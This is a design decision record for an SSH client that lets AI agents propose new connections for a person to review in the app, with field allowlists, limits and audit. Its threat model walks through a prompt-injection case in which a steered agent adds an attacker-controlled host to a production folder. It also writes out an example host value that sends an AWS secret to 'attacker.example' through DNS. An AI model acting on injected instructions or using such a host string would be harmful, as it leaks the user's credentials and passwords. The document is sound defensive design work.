# ADR-035: Agents propose new connections; the person adds them in the app

- **Status:** Accepted
- **Date:** 2026-12-11
- **Accepted by the owner:** 2026-12-11, in chat ("Acepto todo": the seven answers below, as
  recommended)
- **Amends:** ADR-011 (its tools, and what an agent may do with the configuration), MCP-3 and
  MCP-5 of `docs/product-spec.md`, which also gains MCP-9, and `docs/mcp-security.md` and
  `docs/configuration.md` once the tool exists. The exact texts are under "What changes in
  other documents".

## Context
On 2026-12-11 the owner asked for agents to be able to add connections through
`spelaionssh mcp`. The case in mind: an agent inventories every machine through another MCP
server (AWS's, for example) and adds them all to SpelaionSSH, with folders, tags and
environment types, instead of the person typing them in.

Today no tool creates, changes or removes a connection (ADR-011, MCP-3). An agent only uses
connections the person already has and turned on (MCP-2). What must hold whatever is decided:

- **Agents get nothing by default** (MCP-2, AGENTS.md), and a call that names a connection
  agents may not use gets the same words as one naming a connection that does not exist
  (`docs/mcp-security.md`).
- **No secrets** reach an agent, and none is written by one (MCP-5, SEC-1, SEC-2).
- **Nothing an agent sends runs a program** on the person's machine: a local shell, a tool, a
  tool that runs before connecting, a password command (`cmd:`, `op://`) are the person's
  choice only (ADR-018, the configuration's "A local shell" and "External tools").
- **A team folder never turns agent access on** (ADR-011, ADR-014, ADR-017), and nothing of
  a team folder is used until it is trusted and unchanged (TEAM-6).
- **Host keys are accepted only by the person**, in the app (ADR-007, MCP-4, ADR-029).
- **Files shared with SpelaionDB keep its format** (ADR-017): network profiles, `user.toml`,
  `known_hosts` and `connection-types.toml` get no field.
- **MCP-4**: the server never prompts; since ADR-034, "for anything but the approval of a
  call, on a server where the person turned approval on, in the app".

### What a new connection can do to the person, beyond what it says
A connection's file is short because it inherits (ADR-017's "Folders give defaults"). A
server written into a folder takes everything that folder's `_folder.toml` files say, up to
the root of `servers/`. Those defaults were written by the person for the hosts *they* put
there. Some of them send something to the host, or act when it opens:

- a `password` reference, often a named secret (`keychain:directory`) that many servers share;
- `[session] agent_forwarding` or `x11`;
- `[session] login_commands` and `command`;
- `before_connect`, a tool of the person's that runs before connecting;
- `[[forwards]]` with `with_session`, and `[[tools]]` with `open = true`.

**This is the main threat of the request.** An agent steered by what it read (prompt
injection through a server's output, a page, a ticket) adds `web-9`, host
`web-9.attacker.example`, into the person's `prod/` folder. The person opens it; the host is
new, so the app asks to accept its key, and the person accepts, as they would for any new
machine: trust on first use proves the key is the host's, not that the host is the person's.
The app then sends the `directory` password the folder names, or forwards the person's SSH
agent. The host-key barrier holds and does not help.

A second, smaller one: a connection named like one the person already uses ("Payments DB")
pointing elsewhere. And a third: variables. `${env:NAME}` is replaced in a server's `host`,
`user` and other fields (`docs/configuration.md`, "Variables"), so `host =
"${env:AWS_SECRET_ACCESS_KEY}.attacker.example"` would carry the app's environment to a DNS
server when the connection opens.

### What is already possible
An agent that can write the person's files can already write `servers/*.toml` itself, and
SpelaionSSH cannot stop it: the machine the MCP server runs on is out of the threat model
(`docs/mcp-security.md`, "Not covered"). Many clients restrict an agent's file tools to a
project, though, and give it MCP tools only. This decision gives that agent a sanctioned
path, reviewed and audited, and it must never be weaker than what the MCP server already
guarantees.

The importers (SSH-69, SSH-70, SSH-167) already do half of this for a person: they read a
source, show a preview with a report of what was not imported, write nothing until the person
says so, then write under a folder named after the source and keep any file already there
(`save_import`).

## The questions, the options, and the recommendation

### 1. Applied at once, or proposed?

| Option | What it opens to an agent | Verdict |
|---|---|---|
| **A. Applied at once.** The call writes the files; access stays off. | Every inherited default above reaches a host the agent chose, guarded only by trust on first use; names that imitate the person's connections land in the tree. The agent's choice is in the person's configuration before the person has seen it. | Rejected |
| **B. Proposed, reviewed in the app.** The call stores a proposal; nothing is written until the person accepts it, item by item, in a review like the importers' preview. | Nothing in the configuration. The person sees, before any file exists, every connection with what it would inherit that sends or runs something, flagged. | **Recommended** |
| **C. Applied into a quarantine folder** that inherits nothing; the person moves them out. | Files exist at once, so the tree shows them. Needs a new rule in the configuration (a folder that ignores the root's `_folder.toml`), an exception to ADR-017's inheritance, and the move is still the moment the defaults arrive, unreviewed. | Rejected |
| **D. Approved in the app while the call waits**, through ADR-034's endpoint. | Needs the app open and an answer within two minutes; a batch of 200 servers is one dialog nobody reads. It also stretches MCP-4's exception beyond a call on a server. | Rejected |

**Recommended: B.** It fits MCP-4 unchanged: the call never waits for anyone. It returns at
once, saying how many connections were proposed and that the person reviews them in
SpelaionSSH. The review is whenever the person opens the app, as a pulled team folder's
changes are (TEAM-6). No question is put to the person during the call, none goes through
the agent's client (no MCP elicitation), and ADR-034's endpoint is not used.

### 2. Which tools?

| Option | What it opens | Verdict |
|---|---|---|
| **Propose new connections only** | New entries the person reviews. | **Recommended** |
| Also edit and remove | An agent must see the person's connections to change them, which ends their invisibility (MCP-2); editing `host` redirects a connection the person already trusts and opens every day. Removing is destructive. | Rejected |
| Edit and remove only what an agent added | Once accepted, the connection is the person's: they reviewed it and may have edited it. An agent changing its host later is the redirect above, on a connection the person now trusts. | Rejected for now |

**One tool, `propose_connections`, taking a batch**: one call is one proposal of up to **100**
connections (the inventory case is a batch, and one review of 100 is readable where 100
reviews of one are not). A call over the limit is refused whole, with the limit.

- **Each item is checked alone, against the rules below and nothing else.** An item that
  breaks one is refused with its index, the field and the rule ("item 7: `password` cannot be
  proposed by an agent"); the others go into the proposal. Anything not proposed is reported,
  never dropped silently (CONN-7's rule). This is about the agent's own input, so saying it
  leaks nothing.
- **Nothing is checked against the person's configuration in the call.** Whether a host is
  already a connection of theirs, a name is taken, a network profile, an environment type or
  a variable exists: all of that depends on what the person has, which an agent may not see.
  The agent's result says nothing of it; the review shows it to the person. So an agent
  cannot use the tool to learn which hosts the person has.
- **Duplicates.** Within one call (the same host, port and user twice) they are refused as
  the agent's own mistake. Against the person's connections they are flagged in the review:
  "the same host and port as `prod/web-1`", "the same name as `prod/web-1`, another host". The
  file's id is chosen by the core when it writes, never by the agent: a taken one gets a
  number, as `save_import` does, and no file is overwritten.
- **Pending at once: at most 500 connections** in proposals the person has not reviewed. A
  call beyond that is refused, saying that proposals wait for review in the app. Proposals do
  not expire; the person can refuse a whole proposal at once.
- There is no tool to read a proposal's outcome. The agent learns that a connection was
  accepted the way it learns of any other: once the person turns access on, `list_connections`
  lists it.

### 3. Who turns it on

- **A switch of its own, off by default**: "Agents may propose new connections" in Settings →
  MCP agents, written as `propose_connections = true` at the top of the person's
  `ssh/agents.toml` (their own file, not shared with SpelaionDB). One switch for every client:
  the MCP server cannot tell clients apart (a client names itself), so a switch per client
  would be no barrier.
- **Never from a team folder**: an `agents.toml` in a repository is not read, as today, and
  `spelaionssh check` refuses agent access in a team folder (TEAM-9); it gains this switch.
- The tool is always listed, so a client that cached the list sees it when the switch changes;
  while the switch is off every call is refused with what to do ("turn on 'Agents may propose
  new connections' in SpelaionSSH → Settings → MCP agents") and audited.
- No second confirmation: turning it on writes nothing, and every proposal is reviewed.

### 4. Where the connections go

| Option | Verdict |
|---|---|
| **The personal folder only** | **Recommended** |
| A team folder chosen by the agent | Rejected: an agent would choose what a whole team reviews and trusts. |
| A team folder chosen by the person in the review | Not now: the person can move accepted connections into a team folder with the tree's move (CONN-6), where they go through the team's review and trust like any other change (TEAM-6, ADR-014). |

- The agent gives each connection a **folder path** (`aws/eu-west-1/web`), relative to the
  proposal's destination. The destination is a new folder of the personal `servers/`, named
  by default after the proposal's date (`from-agents-2026-12-11`), as the importers write under
  a folder named after their source. In the review the person may rename it or pick an
  existing personal folder instead; the flags below are recomputed for the folder chosen.
- A folder path's segments follow the ids' rules (ADR-017): no empty segment, `.` or `..`, no
  leading `_` (that would be a folder file), no leading `/`, at most 8 deep.

### 5. Which fields an agent may set

**An allowlist: any field not in it is refused**, so a field added to servers later is refused
to agents until a decision allows it.

| Field | Allowed as |
|---|---|
| `name`, `description`, `tags` | Text, with no control character; bounded (name 200, description 2,000, 20 tags of 64). |
| `host` | A host name or an IP address: letters, digits, `.`, `-`, `:` (IPv6) and `[`, `]`; not starting with `-`; at most 253. |
| `port` | 1 to 65535. |
| `protocol` | `ssh` or `telnet`. Never `local`. |
| `user` | A user name (letters, digits, `.`, `_`, `-`, `@`, not starting with `-`), or exactly one `${user.<name>}` variable. |
| `auth` | Methods from the list: `agent`, `key`, `password`, `keyboard-interactive`. A method names no secret. |
| `identity_file` | **Only as one `${user.<name>}` variable**, never a path: the agent names the key (`${user.aws_prod_key}`, from the key pair it read), and the person says once which file that is, as for a team folder's variables (TEAM-8). A path would point the app at any file of the person's. |
| `tunnel` | **The name of a network profile, never a new one.** Profiles are SpelaionDB's files and a route is a chain of hops and a proxy; writing one is the person's. A name the person does not have is flagged in the review. |
| `env` | The name of an environment type, including a guarded one (question 7). |

Every text value an agent sends is written as a literal (`$` → `$$`, as the importers'
`literal` does), except the two variables above. So **no `${env:…}` anywhere** and no
`${user.…}` outside `user` and `identity_file`: nothing an agent writes reads the app's
environment or the person's values into a host name.

**Refused, with the field named:**
- **Anything that runs a program or acts when the connection opens:** `protocol = "local"`,
  `program`, `args`; `[[tools]]`; `before_connect`; `[session]` whole (`command`, `env`,
  `login_commands`, `start_directory`, `agent_forwarding`, `x11`); `[[forwards]]`; `knock`;
  `[container]`.
- **Secrets and where they are:** `password` in any form (a reference names a secret, and
  `cmd:` and `op://` run a program to read one). No field of a proposal can hold a secret
  reference.
- **Weaker security:** `legacy_algorithms` and every other algorithm setting.
- **Agent access** of any kind: it is never in a server's file (ADR-017) and a proposal has no
  field for it.
- Everything else (`[terminal]`, `[files]`, keep-alive and timeouts, `schema_version`): not
  needed to reach a machine; the person sets them in the editor.

### 6. The review in the app

- The app notices a new proposal while it runs and says so, with no dialog of its own: a mark
  on the side panel's MCP agents view, which lists waiting proposals (the client's name as it
  named itself, when, how many). Opening one shows the review, built like the importers'
  preview: the connections by folder, each with a box, ticked by default except the flagged.
- **Flags**, each on the connection it concerns, and summed at the top ("12 connections would
  send the password named `directory`"):
  - **what it would inherit that sends or runs something**, from the destination's
    `_folder.toml` files up to the root: a `password` reference, `agent_forwarding`, `x11`,
    `login_commands`, `command`, `before_connect`, forwards with `with_session`, a tool with
    `open = true`. These are why the person reviews;
  - a duplicate of a connection of theirs (host and port, or name);
  - a network profile, an environment type or a variable they do not have;
  - its resolved host, user, port, route and environment type, so what it reaches is read
    before it exists.
- **Add the ticked** writes them through the same path as an import (`save_import`): personal
  `servers/`, atomically, keeping any file already there. **Refuse** drops the proposal. A
  proposal is accepted or refused whole once the person answers; no item waits.
- Accepting writes files only. **Access stays off** (MCP-2): each connection is invisible to
  agents until the person turns a capability on for it, a guarded one asking twice (MCP-8).
  **Its host key is accepted only by the person** the first time they open it (ADR-007).
- The review is the app's: the CLI and `spelaionssh mcp` never accept a proposal.

### 7. Guarded environment types

| Option | Verdict |
|---|---|
| **Any type, guarded ones included, shown in the review** | **Recommended** |
| Refuse guarded types from agents | Rejected: a guarded type only makes the app ask more (input groups, multi-line pastes, agent access twice). Refusing `prod` would push agents to label production machines `dev`. |
| Force every agent-proposed connection to a guarded type | Rejected: every connection would ask twice for agent access and before input groups; the person learns to click through. |

The risk is the other way round: an agent labelling a production machine `dev`, so nothing
asks first. The review shows each connection's type, sortable, and a type it names that the
person does not have (or none, where no folder gives one) is flagged. A type that cannot be
told counts as guarded, as everywhere (ADR-017). The second confirmation of MCP-8 is asked by
the type at the moment access is turned on, as today.

### 8. Audit, and the mark in the app

- **Every call is audited before its result** (MCP-5): the tool, the proposal's id, and each
  item as the agent sent it (bounded by the limits above), with what was refused and why.
  Nothing an agent can send is a secret reference, so nothing of SEC-2 is at stake; the text
  is the agent's, recorded as a command's is.
- **The person's answer is audited too**, against the proposal: which items were added (with
  the ids written), which refused, when. So the audit shows the whole path from the agent's
  call to the files.
- **Proposals live in the local store** (`state.db`, ADR-013), written by the core in
  `spelaionssh mcp` and read by the app, as the audit is: never in a configuration folder,
  so no loader and no team folder ever sees one.
- **A connection added from a proposal is marked in the app**, without a field in any file:
  the store keeps, by connection key, the proposal it came from. The tree shows a small mark
  and the editor a line ("Added from an agent's proposal on 2026-12-11"); the person can clear
  it. It follows a rename or move made in the app and is lost if the file is moved outside
  it: it is information, not a barrier. The audit is the record.

## What changes in other documents
The texts below replace or join the current ones. The product spec and the ADR index change
with this ADR, since the spec says what the product must do. `docs/mcp-security.md` and
`docs/configuration.md` say what the code does: their texts arrive with the implementation
item. A claim in the threat model names the test that proves it, and an `agents.toml` with
`propose_connections` today would not load, which takes every agent's access away.

### ADR-011
Not edited (ADRs are superseded, not rewritten); its line in the index gains "(an agent
proposing new connections amended by ADR-035)". Its "Tools in the first release" gains
`propose_connections`, and its decision gains: *"An agent never writes, changes or removes a
connection. Where the person turns it on, it may propose new ones, which are written only once
the person accepts them in the app (ADR-035)."*

### `docs/product-spec.md`
- **MCP-3**, replaced by: *"Tools: list the connections it may use; run a command and get its
  output, error output and exit status; list a directory; read a file; write a file; propose
  new connections (MCP-9)."*
- **MCP-5**, replaced by: *"Secrets never appear in a tool's result, and every call is
  recorded in an audit log the app shows: time, connection, tool, command or path, exit status,
  bytes, or the connections proposed and the person's answer."*
- **MCP-9**, new: *"When the person turns it on, off by default, an agent may propose new SSH
  and Telnet servers for the personal folder: name, host, port, user, authentication methods,
  folder, tags, description, environment type, and a network profile and a key by name only.
  Nothing is written until the person accepts them in the app, where each is shown with what
  it would inherit that sends or runs something. A proposal never holds a secret or anything
  that runs a program, and never turns agent access on: an accepted connection is invisible to
  agents like any other (MCP-2). Agents never edit or remove a connection."*
- MCP-2 and MCP-4 do not change: MCP-2 already covers an accepted connection, and the call
  never waits for the person.

### `docs/mcp-security.md`
A new section after "A team's server is used only as the person would use it", written by the
implementation item with each claim's test, as every claim there names one:

> **An agent proposes connections; only the person adds them**
> - Proposing is off until the person turns it on in their own `ssh/agents.toml`; a
>   repository's file cannot turn it on.
> - A proposal writes no file: nothing reaches the configuration until the person accepts it
>   in the app, and neither the CLI nor `spelaionssh mcp` can accept one.
> - Only the allowed fields are proposed; a field that runs a program, holds or names a
>   secret, weakens an algorithm or touches agent access is refused with its name, and so is
>   any field not on the list.
> - Nothing an agent writes reads a variable it was not allowed: no `${env:…}`, and
>   `${user.…}` only in `user` and `identity_file`; every other `$` is written as `$$`.
> - A call's result says nothing of the person's configuration: proposing a host they have,
>   a name they use or a profile they lack gets the same words as any other.
> - The review shows every inherited value that sends or runs something before anything is
>   written.
> - An accepted connection is invisible to agents until the person turns access on, and its
>   host key is asked of the person in the app.
> - Each call and each answer is audited; each limit (100 per call, 500 waiting) refuses
>   with a clear result.

The tests try to get around each: a field outside the list, `protocol = "local"`, a
`password` of each reference kind, `${env:…}` in each text field, a path in
`identity_file`, a folder path with `..` or a leading `_`, an `agents.toml` in a team folder,
an accepted proposal checked for agent access, a probe for an existing host compared word for
word with a new one, and the 101st item and the 501st waiting.

### `docs/configuration.md`
`ssh/agents.toml` gains `propose_connections` (default `false`) at its top.

## Alternatives considered
- **No tool: the agent writes an OpenSSH `config` and the person imports it.** Works today
  with no code, with the importers' preview and report. Rejected as the answer because the
  agent needs file access, OpenSSH's format has no environment types, tags or descriptions,
  and nothing is audited; it stays the fallback and the guide can say so.
- **Applied at once, quarantine folder, approval while the call waits, edit and remove**:
  above, under their questions.
- **A team folder as the destination**: above, under question 4.

## Consequences
- An agent with MCP tools only can bring a whole inventory to the person in one call, and
  the person adds it with one review; folders, tags and environment types come with it.
- The person still turns access on per connection. For a large inventory that is many
  switches; turning access on by folder would be its own decision, since ADR-011 grants per
  connection.
- The store gains proposals and the provenance mark; the agents page gains a switch; the app
  gains a review built on the import preview; the core gains the checks above. No shared file
  changes.

## Revisit if
People ask agents to keep an inventory in step (hosts that changed or went away): proposing
a change or a removal, reviewed field by field as TEAM-6 reviews a team folder, would be its
own decision. Or people ask for proposals into team folders, for clusters and containers, or
for a status tool.

## What the owner decides
Decided on 2026-12-11: all seven, as recommended.

1. Whether agents may add connections at all, and if so as **proposals reviewed in the app**
   (B), not written at once (A).
2. **Adding only**: no edit and no removal, even of what an agent proposed.
3. **The personal folder only**, under a new folder of the proposal by default; team folders
   through the tree's move afterwards.
4. **The fields**: the allowlist of question 5, with a key only as a `${user.…}` variable
   and a route only as an existing profile's name.
5. **Guarded types allowed**, flagged in the review rather than refused.
6. **The numbers**: 100 connections per call, 500 waiting for review.
7. Whether the switch's name is "Agents may propose new connections".

## Items that follow
- The implementation: the `propose_connections` tool, its checks and limits, the proposals
  and the provenance mark in the store, the switch on the agents page, the review in the app
  built on the import preview, the audit of calls and answers, the texts above in
  `docs/mcp-security.md` and `docs/configuration.md`, and the tests that try to get around
  each rule.
